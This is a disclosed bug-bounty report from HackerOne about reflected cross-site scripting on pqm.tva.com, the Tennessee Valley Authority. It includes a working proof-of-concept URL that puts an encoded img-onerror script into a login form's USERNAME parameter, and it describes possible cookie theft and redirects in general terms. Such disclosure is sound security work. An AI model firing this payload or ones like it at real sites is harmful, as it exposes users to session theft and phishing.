---
title: "xss reflected - pqm.tva.com"
type: raw-vuln-report
source: hackerone
program: tennessee-valley-authority
platform_id: "1363001"
url: https://hackerone.com/reports/1363001
severity: medium
state: closed
published: 2023-10-13
submitted: 2021-10-07
fetched_at: 2026-11-04
immutable: true
---

# xss reflected - pqm.tva.com

## Report Details
- **Report ID**: 1363001
- **URL**: https://hackerone.com/reports/1363001
- **State**: Closed
- **Severity**: medium
- **Submitted**: 2021-10-07T17:21:05.511Z
- **Disclosed**: 2023-10-13T12:31:49.078Z

## Reporter
- **Username**: thiagomarques
- **Name**: N/A

## Team
- **Name**: N/A
- **Handle**: tennessee-valley-authority

## Vulnerability Information
POC:

https://pqm.tva.com/siteminderagent/forms/smpwservices.fcc?USERNAME=\u003cimg\u0020src\u003dx\u0020onerror\u003d\u0022confirm(document.domain)\u0022\u003e&SMAUTHREASON=7

## Impact

With the help of xss a hacker or attacker can perform social engineering on users by redirecting them from real website to fake one. hacker can steal their cookies and download a malware on their system, and there are many more attacking scenarios a skilled attacker can perform with xss.

## Attachments
- xss.png
